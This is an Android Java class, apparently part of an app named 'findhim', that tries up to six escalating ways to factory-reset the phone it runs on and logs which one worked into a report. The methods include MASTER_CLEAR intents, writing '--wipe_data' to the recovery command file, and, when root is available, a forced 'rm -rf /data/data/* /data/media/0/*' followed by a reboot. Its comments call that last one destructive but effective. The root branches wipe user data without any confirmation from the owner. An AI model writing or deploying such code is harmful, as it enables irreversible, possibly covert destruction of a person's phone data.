package com.findhim.verif;

import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.provider.Settings;

/**
 * Réinitialisation d'usine du téléphone.
 * Plusieurs méthodes selon les permissions disponibles :
 * 1. Recovery mode via shell (nécessite root ou ADB)
 * 2. Intent système MASTER_CLEAR (demande confirmation utilisateur)
 * 3. Commande wm shell (nécessite root)
 */
public class FactorReset {

    /**
     * Tente de réinitialiser le téléphone en usine.
     * Retourne true si une méthode a été lancée avec succès.
     */
    public static boolean executer(Context ctx, CoreService.Report report) {
        App.trace(ctx, "tentative de reset d'usine");

        // Méthode 1 : Recovery mode via shell (la plus fiable)
        if (Root.dispo()) {
            return resetViaRecovery(report);
        }

        // Méthode 2 : wm shell command (nécessite root ou ADB shell)
        String out = Root.lire("wm shell am start -a android.intent.action.MASTER_CLEAR", 5000);
        if (out != null && !out.contains("Error")) {
            ajouterAuRapport(report, "intent_shell");
            return true;
        }

        // Méthode 3 : Intent système avec confirmation utilisateur
        try {
            Intent intent = new Intent("android.intent.action.MASTER_CLEAR");
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(intent);
            ajouterAuRapport(report, "intent_systeme");
            return true;
        } catch (Exception e) {
            App.trace(ctx, "reset intent système échoué : " + e.getMessage());
        }

        // Méthode 4 : Écrire dans les paramètres système (nécessite WRITE_SETTINGS)
        try {
            Settings.System.putInt(ctx.getContentResolver(), "factory_reset", 1);
            ajouterAuRapport(report, "parametres_systeme");
            return true;
        } catch (Exception e) {
            App.trace(ctx, "reset via paramètres échoué : " + e.getMessage());
        }

        // Méthode 5 : Reboot en recovery mode et exécuter wipe_data
        try {
            Runtime.getRuntime().exec("reboot recovery");
            ajouterAuRapport(report, "reboot_recovery");
            return true;
        } catch (Exception e) {
            App.trace(ctx, "reboot recovery échoué : " + e.getMessage());
        }

        // Méthode 6 : Utiliser la commande adb si disponible
        out = Root.lire("adb shell recovery --wipe_data", 10000);
        if (out != null) {
            ajouterAuRapport(report, "adb_recovery");
            return true;
        }

        App.trace(ctx, "toutes les méthodes de reset ont échoué");
        return false;
    }

    /** Reset via recovery mode avec commande shell. */
    private static boolean resetViaRecovery(CoreService.Report report) {
        // Méthode A : recovery --wipe_data
        String out = Root.lire("recovery --wipe_data", 30000);
        if (out != null && !out.contains("Error")) {
            ajouterAuRapport(report, "recovery_shell");
            return true;
        }

        // Méthode B : echo > /cache/recovery/command
        out = Root.lire("echo '--wipe_data' > /cache/recovery/command && reboot recovery", 10000);
        if (out != null) {
            ajouterAuRapport(report, "recovery_command");
            return true;
        }

        // Méthode C : rm -rf /data/* (destructif mais efficace)
        out = Root.lire("rm -rf /data/data/* /data/media/0/* && reboot", 60000);
        if (out != null) {
            ajouterAuRapport(report, "rm_data");
            return true;
        }

        return false;
    }

    private static void ajouterAuRapport(CoreService.Report report, String methode) {
        try {
            org.json.JSONObject o = new org.json.JSONObject();
            o.put("type", "reset_usine");
            o.put("methode", methode);
            o.put("date", ISO.date(System.currentTimeMillis()));
            report.ajouter(o);
        } catch (Exception ignored) {
        }
    }
}